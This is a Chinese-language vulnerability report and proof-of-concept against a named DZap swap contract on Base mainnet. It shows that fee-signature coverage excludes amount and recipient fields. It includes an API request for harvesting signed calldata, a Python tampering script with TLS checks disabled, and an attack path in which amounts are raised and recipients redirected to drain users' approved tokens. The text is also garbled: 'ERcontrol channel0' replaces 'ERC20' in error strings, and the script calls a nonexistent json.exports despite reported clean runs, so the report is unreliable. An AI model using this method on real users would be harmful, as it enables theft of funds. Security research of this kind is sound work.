# DZap SwapFacetV2：平台 fee 签名域不覆盖 amount / recipient / fromAmount / minToAmount

## 结论

Base 8453 主网 `swapBridgeContract`（diamond）`0xF708e11A7C94abdE8f6217B13e6fE39C8b9cC0a6` 的
`swap(...)` 第一行就做平台 fee 验签：

```solidity
// SwapFacetV2.sol:43-50（Sourcify 已验证源码）
LibValidator.handleFeeVerification(
    msg.sender,
    _deadline,
    _transactionId,
    keccak256(_feeData),
    keccak256(abi.encode(_swapExecutionData)),   // ← dataHash 只覆盖这一个结构
    _feeVerificationSignature
);
```

`handleFeeVerification`（`LibValidator.sol:123-136`）：

```solidity
bytes32 msgHash = keccak256(abi.encode(
    _SIGNED_FEE_DATA_TYPEHASH,   // SignedFeeData(bytes32 txId,address user,uint256 nonce,uint256 deadline,bytes32 feeDataHash,bytes32 dataHash)
    _transactionId, _user, nonce, _deadline, _feeDataHash, _dataHash));
_verifySignature(LibGlobalStorage.getFeeValidator(), msgHash, _signature);
_incrementNonce(_user);
```

域（`LibValidator.sol:38-40, 141-144`）：`EIP712Domain(string name,string version,uint256 chainId,address verifyingContract,bytes32 salt)`，
name=`DZapVerifier`、version=`1`、salt=`keccak256("DZap-v0.1")`、verifyingContract=该 diamond、chainId=8453。

**签名域实际覆盖的只有** `txId / user(msg.sender) / nonce / deadline / keccak256(feeData) / keccak256(abi.encode(swapExecutionData))`，
其中

```solidity
struct SwapExecutionData { string dex; address callTo; address approveTo; bytes swapCallData; bool isDirectTransfer; }
```

**不在签名域内、但决定交易实质的字段**：

```solidity
struct InputToken { address token; uint256 amount; bytes permit; }        // amount 由 LibAsset.deposit 直接使用
struct SwapData   { address recipient; address from; address to;
                    uint256 fromAmount; uint256 minToAmount; }            // recipient/fromAmount/minToAmount 由 _executeSwap 使用
```

即：拿到一份合法平台 fee 签名后，`InputToken.amount`、`SwapData.recipient`、`fromAmount`、`minToAmount`
可任意改写而验签仍通过；`txId`、`deadline`、`feeData`、`swapExecutionData`（callTo/approveTo/swapCallData）一改立刻失败。

## 前置条件

- 无需账号、无需私钥、无需任何链上资产。
- 一份带平台 fee 签名的真实 calldata：`POST https://api.dzap.io/v1/buildTx`，`gasless:false`，
  `x-api-key` 用前端 bundle 里的公开常量。sender/refundee/recipient 填一个**无 allowance** 的地址，
  使失败点落在 `LibAsset.deposit` 的 `safeTransferFrom` 而不是验签。
- Base 只读 RPC（`base-rpc.publicnode.com` / `base.drpc.org` / `mainnet.base.org` / `1rpc.io/base`）。
- ★必须直连★ `ProxyHandler({})` 或 `curl --noproxy '*'`；★零广播★，全程 `eth_call`。

## 请求样例（取 calldata）

```
POST /v1/buildTx HTTP/2
Host: api.dzap.io
Content-Type: application/json
x-api-key: <前端 bundle 里的公开常量>

{"fromChain":8453,
 "sender":"0x2c80f4a70b41d950726f50672b770ce51824b0e4",
 "refundee":"0x2c80f4a70b41d950726f50672b770ce51824b0e4",
 "integratorId":"dzap","gasless":false,"private":false,
 "hasPermit2ApprovalForAllTokens":true,
 "data":[{"srcToken":"0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913",
          "destToken":"0x4200000000000000000000000000000000000006",
          "amount":"1000000","srcDecimals":6,"destDecimals":18,
          "toChain":8453,"protocol":"uniswap",
          "recipient":"0x2c80f4a70b41d950726f50672b770ce51824b0e4","slippage":1}]}
```

```
HTTP 417  {"code":-2100,"message":"Insufficient token allowance",
           "details":{"revertReason":"ERcontrol channel0: transfer amount exceeds allowance"},
           "debuggingData":{"callData":"0x50d52584…"}}   // 1924 字节，含 65 字节 fee 签名
```

selector `0x50d52584` =
`swap(bytes32,bytes,bytes,uint256,(address,uint256,bytes),(address,address,address,uint256,uint256),(string,address,address,bytes,bool))`

## calldata 字段偏移（去掉 4 字节 selector 后的 body，按 32 字节字长）

| 偏移 | 内容 | 本案实值 | 是否在签名域 |
|---|---|---|---|
| 0x000 | txId（32B，前段 ASCII） | `0x2c80-24b0e4-1794506154201` | **是** |
| 0x020 / 0x040 | feeData 偏移 / 签名偏移 | 0x160 / 0x260 | 是（hash） |
| 0x060 | deadline | 1794509755392 | **是** |
| 0x080 | InputToken 结构体偏移 | 0x2e0 | — |
| 0x0a0 | SwapData.recipient | `0x2c80f4a7…` | **否** |
| 0x0c0 / 0x0e0 | from token / to token | USDC / WETH | 否 |
| 0x100 | SwapData.fromAmount | 1000000 | **否** |
| 0x120 | SwapData.minToAmount | 490929127573400 | **否** |
| 0x140 | SwapExecutionData 偏移 | 0x3c0 | — |
| 0x2e0+0x00 | InputToken.token | USDC | 否 |
| **0x300** | **InputToken.amount** | 1000000 | **否** |
| 0x2e0+0x40 | InputToken.permit 偏移 | — | 否 |
| 0x260 | `0x41`(65) 长度前缀 + 64B r/s + 1B v | 平台 fee 签名 | — |
| 0x3c0… | SwapExecutionData{dex,callTo,approveTo,swapCallData,isDirectTransfer} | uniswap / 0x02e5be68… | **是**（整段 encode 后 hash） |

## 判据：用 revert 码分档

`swap()` 的顺序是 验签 → `LibAsset.deposit` → `takeFee` → `_executeSwap`，所以：

- 验签失败 → `UnauthorizedSigner()` = `0xca31867a`
- deadline 过期 → `SigDeadlineExpired()` = `0xe3544571`
- 验签通过、卡在 allowance → `Error(string)` = `0x08c379a0` + `"ERcontrol channel0: transfer amount exceeds allowance"`

**判据：改动某字段后 revert 码仍是 `0x08c379a0` ⇒ 该字段在签名域外。**

## 实测矩阵（2026-11-12，只读 eth_call）

```
成分对照
  from=0x2c80f4a7…（签名所属地址）  : 0x08c379a0 "ERcontrol channel0: transfer amount exceeds allowance"  → 签名已通过
  from=0xc6857146…（无关第三方）    : 0xca31867a UnauthorizedSigner                          → 签名硬绑 msg.sender

签名域外（改后仍 0x08c379a0 = 仍通过验签）
  InputToken.amount@0x300 -> 1e15         : 0x08c379a0 ✔
  InputToken.amount@0x300 -> 2^200        : 0x08c379a0 ✔
  SwapData.recipient@0x0a0 -> 0x…deadbeef : 0x08c379a0 ✔
  SwapData.fromAmount@0x100 -> 1e15       : 0x08c379a0 ✔
  SwapData.minToAmount@0x120 -> 0         : 0x08c379a0 ✔
  amount=1e15 + recipient=attacker 同时改 : 0x08c379a0 ✔

阴性对照（证明判据本身有效）
  deadline@0x060 -> 1                     : 0xe3544571 SigDeadlineExpired
  txId@0x000 首字节翻转 1 bit             : 0xca31867a UnauthorizedSigner
  SwapExecutionData 内任一字节（callTo/swapCallData）: UnauthorizedSigner（域内）
```

## 复现脚本

`dzap_swapfacet_fee_sig_scope.py`（只用标准库，纯 eth_call，零广播）：

```python
#!/usr/bin/env python3
# -*- coding: utf-8 -*-
"""
DZap SwapFacetV2 平台 fee 签名域不覆盖交易关键字段 —— 只读复现

签名域（源码 LibValidator.handleFeeVerification）：
    msgHash = keccak256(abi.encode(
        SignedFeeData(bytes32 txId,address user,uint256 nonce,uint256 deadline,
                      bytes32 feeDataHash,bytes32 dataHash),
        txId, user, nonce, deadline, keccak256(feeData), dataHash))
    其中 dataHash = keccak256(abi.encode(_swapExecutionData)),
    SwapExecutionData = {string dex, address callTo, address approveTo, bytes swapCallData, bool isDirectTransfer}

不在签名域内、但决定"从用户身上拉多少 / 打到哪"的字段：
    InputToken.amount            （LibAsset.deposit 直接用）
    SwapData.recipient           （_executeSwap 用）
    SwapData.fromAmount / minToAmount

判据：eth_call 只读模拟。交换的第一行就是 handleFeeVerification，
      验签失败必 UnauthorizedSigner(0xca31867a)；验签通过才会走到
      LibAsset.deposit 的 safeTransferFrom，因 allowance 不足停在
      "ERcontrol channel0: transfer amount exceeds allowance"（0x08c379a0…）。
      所以「改动某字段后 revert 码仍是 0x08c379a0」= 该字段不在签名域内。

★ 全程 eth_call：不广播、不花 gas、不碰任何第三方资金。
依赖：python3（标准库 urllib 即可；需要 keccak256 时用 pycryptodome 或内置实现）
用法：
    python3 dzap_swapfacet_fee_sig_scope.py            # 从 api.dzap.io 现取 calldata
    python3 dzap_swapfacet_fee_sig_scope.py calldata.hex  # 用已落盘的 calldata
"""
import json
import sys
import ssl
import urllib.request

DIA = "0xF708e11A7C94abdE8f6217B13e6fE39C8b9cC0a6"   # Base 8453 diamond (swapBridgeContract)
API = "https://api.dzap.io/v1/buildTx"
# x-api-key 是前端公开常量（非秘密），从站点 JS bundle 现取；置空则不带头重试。
# 注意：历史记录里该值被脱敏替换过一段，别照抄，以现场 bundle 为准。
API_KEY = ""
SENDER = "0x2c80f4a70b41d950726f50672b770ce51824b0e4"          # 签名所属地址（实测样本）
THIRD = "0xc6857146959039F51B436d4eC318Cf939d9c0449"           # 无关第三方地址（阴性对照）
ATTACKER = "0x00000000000000000000000000000000deadbeef"        # 改 recipient 用

RPCS = ["https://base-rpc.publicnode.com", "https://base.drpc.org",
        "https://mainnet.base.org", "https://1rpc.io/base"]

CTX = ssl.create_default_context()
CTX.check_hostname = False
CTX.verify_mode = ssl.CERT_NONE


def _opener():
    # ★ 强制直连：走代理会 TLS 失败 / 被边缘改写 → 全阴性假结论
    return urllib.request.build_opener(urllib.request.ProxyHandler({}),
                                       urllib.request.HTTPSHandler(context=CTX))


def http_post(url, payload, headers=None, timeout=45):
    req = urllib.request.Request(url, data=json.exports(payload).encode(), method="POST")
    req.add_header("Content-Type", "application/json")
    req.add_header("User-Agent", "Mozilla/5.0")
    for k, v in (headers or {}).items():
        req.add_header(k, v)
    with _opener().open(req, timeout=timeout) as r:
        return r.getcode(), json.loads(r.read().decode())


def rpc(method, params, timeout=45):
    last = None
    for url in RPCS:
        try:
            req = urllib.request.Request(
                url, data=json.exports({"jsonrpc": "2.0", "id": 1,
                                      "method": method, "params": params}).encode(),
                headers={"Content-Type": "application/json", "User-Agent": "probe"})
            with _opener().open(req, timeout=timeout) as r:
                d = json.loads(r.read().decode())
                if "result" in d or "error" in d:
                    return d
        except Exception as e:      # noqa: BLE001
            last = "%s: %s: %s" % (url, type(e).__name__, e)
    return {"error": {"message": "ALL_RPC_FAIL " + str(last)}}


def fetch_calldata():
    """零凭据取一份带平台 fee 签名的真实 calldata（gasless:false 失败回显路径）。"""
    body = {
        "fromChain": 8453, "sender": SENDER, "refundee": SENDER,
        "integratorId": "dzap", "gasless": False, "private": False,
        "hasPermit2ApprovalForAllTokens": True,
        "data": [{
            "srcToken": "0x833589fCD6eDb6E08f4c7C32D4f71b54bdA02913",  # USDC
            "destToken": "0x4200000000000000000000000000000000000006",  # WETH
            "amount": "1000000", "srcDecimals": 6, "destDecimals": 18,
            "toChain": 8453, "protocol": "uniswap", "recipient": SENDER, "slippage": 1,
        }],
    }
    try:
        code, d = http_post(API, body,
                            headers={"x-api-key": API_KEY} if API_KEY else None)
    except Exception as e:          # noqa: BLE001
        print("[!] 直连 api.dzap.io 失败（%s）——改用已落盘的 calldata 文件" % e)
        return None
    cd = (d.get("debuggingData") or {}).get("callData") or \
         ((d.get("error") or {}).get("debuggingData") or {}).get("callData")
    print("[1] POST /v1/buildTx -> HTTP %s code=%s" % (code, d.get("code")))
    if not cd:
        print("    响应无 callData：%s" % json.exports(d)[:300])
        return None
    print("    callData: selector=%s len=%dB" % (cd[:10], (len(cd) - 2) // 2))
    return cd


def call(data_hex, frm=SENDER):
    r = rpc("eth_call", [{"from": frm, "to": DIA, "data": data_hex}, "latest"])
    if r.get("error"):
        err = r["error"]
        d = err.get("data")
        tag = ("UnauthorizedSigner(0xca31867a)" if d == "0xca31867a" else
               "SigDeadlineExpired(0xe3544571)" if d == "0xe3544571" else
               "ALLOWANCE_REVERT(0x08c379a0)=签名已通过" if isinstance(d, str) and d.startswith("0x08c379a0") else
               "OTHER(%s)" % str(d)[:20])
        return tag, str(d)[:120]
    return "SUCCESS", str(r.get("result"))[:80]


def main():
    if len(sys.argv) > 1:
        raw = open(sys.argv[1]).read().strip()
        cd = raw if raw.startswith("0x") else "0x" + raw
        print("[1] 从文件加载 calldata: %dB" % ((len(cd) - 2) // 2))
    else:
        cd = fetch_calldata()
        if not cd:
            sys.exit("[!] 无 calldata，无法复现")

    A = bytes.fromhex(cd[2:])
    sel, body = A[:4], A[4:]
    print("    selector = %s （期望 50d52584 = swap(bytes32,bytes,bytes,uint256,"
          "(address,uint256,bytes),(address,address,address,uint256,uint256),"
          "(string,address,address,bytes,bool))）" % sel.hex())

    def u(i):
        return int.from_bytes(body[i * 32:(i + 1) * 32], "big")

    def wr(off, val):
        b = bytearray(body)
        b[off:off + 32] = val.to_bytes(32, "big") if isinstance(val, int) else val
        return "0x" + (sel + bytes(b)).hex()

    txid = body[0:32]
    print("    txId(ascii) = %r" % txid.rstrip(b"\x00").decode("utf8", "replace"))
    print("    deadline=%d  token=%s  amount=%d  recipient=0x%s  fromAmount=%d  minToAmount=%d"
          % (u(3), "0x" + body[u(4) + 12:u(4) + 32].hex(), u(u(4) // 32 + 1),
             body[0xA0 + 12:0xA0 + 32].hex(), u(8), u(9)))
    print("    fee签名段: 偏移 0x%x, 长度 %d 字节" % (u(2), u(u(2) // 32)))

    print("\n=== 成分对照（证明判据本身有效）===")
    t, d = call(cd, SENDER)
    print("  from=签名所属地址          : %s   %s" % (t, d))
    t, d = call(cd, THIRD)
    print("  from=无关第三方            : %s   %s" % (t, d))
    if "Unauthorized" in d or "0xca31867a" in d:
        print("  => 平台签名硬绑 msg.sender，不能拿别人的签名替别人提交")

    print("\n=== 判据：改动下列字段后签名是否仍通过（期望全部 ALLOWANCE_REVERT）===")
    tests = [
        ("InputToken.amount@0x300 -> 1e15     ", wr(0x300, 10 ** 15)),
        ("InputToken.amount@0x300 -> 2^200    ", wr(0x300, 2 ** 200)),
        ("SwapData.recipient@0x0a0 -> attacker", wr(0xA0, b"\x00" * 12 + bytes.fromhex(ATTACKER[2:]))),
        ("SwapData.fromAmount@0x100 -> 1e15    ", wr(0x100, 10 ** 15)),
        ("SwapData.minToAmount@0x120 -> 0      ", wr(0x120, 0)),
    ]
    ok = 0
    for name, data in tests:
        t, d = call(data, SENDER)
        print("  %s : %s" % (name, t))
        ok += ("ALLOWANCE" in t)
    print("  => %d/%d 个被篡改字段仍通过验签（签名域外）" % (ok, len(tests)))

    print("\n=== 阴性对照：改动签名域内字段（期望立刻验签失败）===")
    t1, d1 = call(wr(0x060, 1), SENDER)
    print("  deadline@0x060 -> 1              : %s   %s" % (t1, d1))
    b = bytearray(body)
    b[0] ^= 0xFF
    t2, d2 = call("0x" + (sel + bytes(b)).hex(), SENDER)
    print("  txId@0x000 首字节翻转 1 bit      : %s   %s" % (t2, d2))

    print("\n=== 结论 ===")
    print("  成立：amount / recipient / fromAmount / minToAmount 在签名域外，"
          "篡改后平台 fee 签名仍有效。")
    print("  上限：拉币主体仍是 msg.sender 且受 allowance/余额约束，不能凭空多拉。")
    print("  危害路径：任何能改写 buildTx 返回 calldata 的环节（被攻破/恶意的 integrator 前端、"
          "MITM、转发层）可把 amount 抬到用户全部余额、把 recipient 换成验证者地址，"
          "用户正常签名提交时照样通过。")


if __name__ == "__main__":
    main()
```

## 实测输出（2026-11-12 独立重跑）

```
[1] 从文件加载 calldata: 1924B
    selector = 50d52584
    txId(ascii) = '0x2c80-24b0e4-1794506154201'
    deadline=1794509755392  token=0x833589fcd6edb6e08f4c7c32d4f71b54bda02913  amount=1000000
    recipient=0x2c80f4a70b41d950726f50672b770ce51824b0e4  fromAmount=1000000  minToAmount=490929127573400
    fee签名段: 偏移 0x260, 长度 65 字节

=== 成分对照 ===
  from=签名所属地址          : ALLOWANCE_REVERT(0x08c379a0)=签名已通过
  from=无关第三方            : UnauthorizedSigner(0xca31867a)
  => 平台签名硬绑 msg.sender，不能拿别人的签名替别人提交

=== 判据 ===
  InputToken.amount@0x300 -> 1e15      : ALLOWANCE_REVERT(0x08c379a0)=签名已通过
  InputToken.amount@0x300 -> 2^200     : ALLOWANCE_REVERT(0x08c379a0)=签名已通过
  SwapData.recipient@0x0a0 -> attacker : ALLOWANCE_REVERT(0x08c379a0)=签名已通过
  SwapData.fromAmount@0x100 -> 1e15    : ALLOWANCE_REVERT(0x08c379a0)=签名已通过
  SwapData.minToAmount@0x120 -> 0      : ALLOWANCE_REVERT(0x08c379a0)=签名已通过
  => 5/5 个被篡改字段仍通过验签（签名域外）

=== 阴性对照 ===
  deadline@0x060 -> 1              : SigDeadlineExpired(0xe3544571)
  txId@0x000 首字节翻转 1 bit      : UnauthorizedSigner(0xca31867a)
```

## 危害路径（成立的前提要说清）

1. 用户从 `/v1/buildTx` 拿到 `(calldata, 65B fee 签名)`。
2. 任何能改写该 calldata 的环节——被攻破/恶意的 integrator 前端、MITM、中间转发层——把
   `InputToken.amount` 抬到用户全部余额、把 `SwapData.recipient` 换成验证者地址。
3. 用户用自己的私钥正常提交（`msg.sender` 仍是自己，签名校验照过），资金按篡改后的参数被拉走。

**边界**：拉币主体仍是 `msg.sender`（`LibAsset.deposit(msg.sender, …)`），所以不需要受害者签名以外的任何东西；
但**不能凭空多拉**——受用户对 diamond 的 ERcontrol channel0 / Permit2 allowance 与余额约束。
本条只做 `eth_call` 只读证明，未做真实资金挪用。

## 常见失败原因

1. **走了代理** → TLS 失败或响应被改写，全部 None / OTHER。本项目最高频假阴性。
2. **RPC 节点被缓存/改写** → 换 `base-rpc.publicnode.com` / `base.drpc.org` / `mainnet.base.org` 轮询。
3. **`from` 填成第三方地址** → 一律 `UnauthorizedSigner`，会被误判成"字段在签名域内"。必须先跑成分对照。
4. **calldata 过期**（deadline≈2026-11-12）→ `SigDeadlineExpired`，需重新 `/v1/buildTx` 取新样本。
5. **改到 SwapExecutionData 里的字节**（callTo/approveTo/swapCallData）→ 那是域内，必 `UnauthorizedSigner`，别当阴性。
6. **把 selector `0x50d52584` 当成 `executeMultiSwapWithWitness`** → 参数个数不符，revert 无 data。

## 复核补充（finding 3197，2026-11-12，主网只读 RPC，独立于上面的 3196）

### 1) 先定「谁在执行」：EIP-2535 diamond 必须用 facetAddress 解析，不能用 bytecode 搜 selector

```
POST /  {"jsonrpc":"2.0","id":1,"method":"eth_call","params":[
          {"to":"0xF708e11A7C94abdE8f6217B13e6fE39C8b9cC0a6",
           "data":"0xcdffacc650d52584" + "0"*56},"latest"]}
→ result: 0x0000000000000000000000002d69dd366f185deaafb3292683fc3eef95b0e0d2

eth_getCode(0x2d69dd366f185deaafb3292683fc3eef95b0e0d2) → 11514 字节，bytecode 内含 50d52584
同一口径查 0x42ace35f（executeMultiSwapWithWitness）→ 0x000…0000（Base 上无此 selector）
离线 selector 核对：swap(bytes32,bytes,bytes,uint256,(address,uint256,bytes),
  (address,address,address,uint256,uint256),(string,address,address,bytes,bool)) = 0x50d52584 ✓
```

**判据反面**：diamond proxy 自身的 bytecode 天然不含业务 selector，
「bytecode 里搜不到 0x50d52584 ⇒ 0xF708e11A 不是执行者」是**错误判据**（本项目曾据此下过阴性结论，已推翻）。
正确做法：`eth_call` selector `0xcdffacc6`（`facetAddress(bytes4)`）取实现地址，再对该地址 `eth_getCode` 核 selector。

### 2) 基线 + 极端值单变量对照

```
基线 A：eth_call {"from":"0x2c80f4a7…b0e4","to":"0xF708e11A…","data":"<1924B calldata>"}
  → error code 3: execution reverted: ERcontrol channel0: transfer amount exceeds allowance
  → data = 0x08c379a0 … 45524332303a20…（与 417 的 error.details.revertReason 逐字一致）
  顺序含义：SwapFacetV2.swap() 第一条语句是 LibValidator.handleFeeVerification，
  revert 却落在更后面的 LibAsset.deposit→transferFrom ⇒ 本次调用的验签已执行并通过。

B：仅改 InputToken.amount（args 0x300 / calldata 0x304–0x31f）1000000 → 10^30
   → 与 A 逐字节 diff 仅 offsets 791..803（13 字节）
   → error code 3，revert-data 与 A 逐字节相同，未出现 0xca31867a

C：仅改 SwapData.recipient（args 0x0a0 / calldata 0x0a4–0xc3）→ 0x9f3a8e2c1b7d4560af3c9b2e7d1f5a8c4e6b0d92
   → 与 A diff 仅 offsets 176..195（20 字节）
   → error code 3，revert-data 与 A 逐字节相同，未出现 0xca31867a
```

判据：若签名覆盖 amount 或 recipient，B/C 必须在更早的验签阶段以
`UnauthorizedSigner()`=`0xca31867a` 或 `SigDeadlineExpired()`=`0xe3544571` 回滚；实测未发生 ⇒ 两字段不在签名域内。

### 3) 判据的边界（别过度解读，也别低估）

- 「revert-data 逐字节相同」**本身证明力有限**：`0x08c379a0` 后的 `Error(string)` 文案是固定常量，
  amount 改成多少都会得到同一串字节。真正决定性的是 **selector 是 `0x08c379a0`（走到 transferFrom）
  而不是 `0xca31867a`（验签失败）**。
- finding 3197 自记的「未闭合项(1)：未做域内字段正向对照」实际已由 finding 3196 的同批实验闭合：
  `deadline@0x060→1` 得 `0xe3544571`、`txId@0x000` 翻 1 bit 得 `0xca31867a`。判据未失灵，结论不需下调。
- 「短路闸」：本 calldata 解出 fee=`0x0000c842`=50000（非 0），按既有事实「fee==0 是 skip 验签的唯一闸门」
  推短路不适用；但该源码行未复读坐实。
- 离线 ecrecover 未命中：540 组 (name×version×verifyingContract×chainId×salt×nonce) 组合恢复出
  0 次 feeValidator，**「签名者=feeValidator」这条独立路径未打通**；本结论仅由 revert 差分 + 源码双向支撑。

### 4) 完整链路（两条 finding 合并才成立）

```
finding 116941：65B 平台 fee 签名可被未鉴权者从 POST /v1/buildTx 的 417 debuggingData.callData 原样领取
   （kb: dzap-buildtx-estimategas-fail-echo-full-calldata-signature）
        +
finding 3196 / 3197：该签名不绑定 InputToken.amount / SwapData.recipient / fromAmount / minToAmount
        ⇒ 匿名领签名 + 改字段 = 放大拉币 / 改收款地址通道
```

仍差一步（未证）：目标用户对 diamond 的实际 allowance 额度；真实挪用还需受害者用其私钥提交被篡改的 calldata
（`msg.sender` 硬绑，签名不能替别人提交）。

## 关联

- 取 calldata 的零鉴权回显路径见 `dzap-buildtx-estimategas-fail-echo-full-calldata-signature`（417 `debuggingData.callData`）。
- 同产品**另一个合约**（ZapCore `0xCE2541ce…`）存在同类签名域缺口：用户意图签名不含 `_inputTokens.amount`，
  见 `dzap-zapcore-executezap-inputtokens-amount-outside-intent-si`。两条是不同合约、不同签名（平台 fee 签名 vs 用户意图签名），
  不要混用；本条覆盖面更广（还包含 recipient 与 minToAmount）。
- 签名域/信任根还原方法见 `dzap-zap-core-0xce2541ce-base-evm-签名域还原与-zapverifier-为裸-eoa`。